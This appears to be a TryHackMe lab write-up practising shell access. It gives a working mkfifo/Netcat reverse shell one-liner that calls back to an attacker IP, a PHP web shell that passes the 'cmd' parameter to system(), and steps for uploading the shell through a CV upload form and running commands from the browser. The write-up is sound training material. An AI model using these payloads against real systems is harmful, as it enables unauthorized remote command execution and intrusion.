# Shells Practice

## Objective

Practise getting shell access in two ways. First, catch a reverse shell with a Netcat listener. Second, upload a PHP web shell and run commands through the browser.

## Tools Used

- Netcat (`nc`)
- PHP web shell (`shell.php`)
- Web browser

## What I Did

### Reverse Shell

1. I started a Netcat listener on port 8888:

```bash
nc -nvlp 8888
```

![Netcat listener on port 8888](../../assets/Pasted%20image%2020260822202327.png)

*Figure: Netcat listener started with nc -nvlp 8888.*

2. I submitted the pipe reverse shell payload. It pointed back to `10.49.101.85` on port `8888`:

```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 10.49.101.85 8888 >/tmp/f
```

![Reverse shell payload submitted](../../assets/Pasted%20image%2020260822202338.png)

*Figure: The pipe reverse shell payload submitted in the input field.*

3. The listener received a connection from `10.49.128.21`. The shell had no tty, so job control was turned off. I listed the files and read `hello.txt`. It said "Hello TryHackMe!".

![Reverse shell connection received](../../assets/Pasted%20image%2020260822202355.png)

*Figure: Connection received on the listener. The ls output shows hello.txt, index.php, and style.css, and cat hello.txt shows "Hello TryHackMe!".*

4. I moved to the root directory and listed it. I saw `flag.txt` in the root directory.

![Listing the root directory](../../assets/Pasted%20image%2020260822202408.png)

*Figure: Root directory listing showing flag.txt among the system folders.*

### Web Shell

5. I created a PHP web shell in nano. It runs the command passed in the `cmd` parameter:

```php
<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

![PHP web shell code in nano](../../assets/Pasted%20image%2020260822203402.png)

*Figure: The PHP web shell code in GNU nano, using system() on the cmd parameter.*

6. I selected `shell.php` in the upload form and uploaded it through the "Upload Your CV" form.

![Uploading shell.php](../../assets/Pasted%20image%2020260822203416.png)

*Figure: The upload form with shell.php selected.*

7. The page said all files are stored in the `/uploads/` directory.

![Uploads directory message](../../assets/Pasted%20image%2020260822203443.png)

*Figure: Message stating that all files are stored in the /uploads/ directory.*

8. I opened the web shell in the browser and passed a command to list the root directory and read the flag:

```text
http://10.49.128.21:8082/uploads/shell.php?cmd=cd /; ls; cat flag.txt
```

![Running a command through the web shell](../../assets/Pasted%20image%2020260822203336.png)

*Figure: Browser URL calling shell.php with the cmd parameter to list the root directory and read flag.txt.*

9. The output showed the root directory listing, including `flag.txt`, followed by the flag value.

![Web shell command output](../../assets/Pasted%20image%2020260822203311.png)

*Figure: Web shell output showing the root directory listing and the flag.*

## Findings

- The reverse shell connected back to the listener on port 8888.
- The web root contained `hello.txt`, `index.php`, and `style.css`.
- A `flag.txt` file was present in the root directory.
- The upload form accepted `shell.php` and stored it in `/uploads/`.
- Commands passed through the `cmd` parameter executed on the server.

## What I Learned

- A listener must be running before the reverse shell payload is triggered.
- A shell without a tty still allows basic commands such as `ls` and `cat`.
- If an upload form accepts PHP files, a small web shell can give command execution.
- Knowing where uploads are stored is needed to call the web shell.

## Conclusion

Both methods gave command execution on the target. The reverse shell gave an interactive session. The web shell gave command output through the browser. Both were used to reach the flag in the root directory.
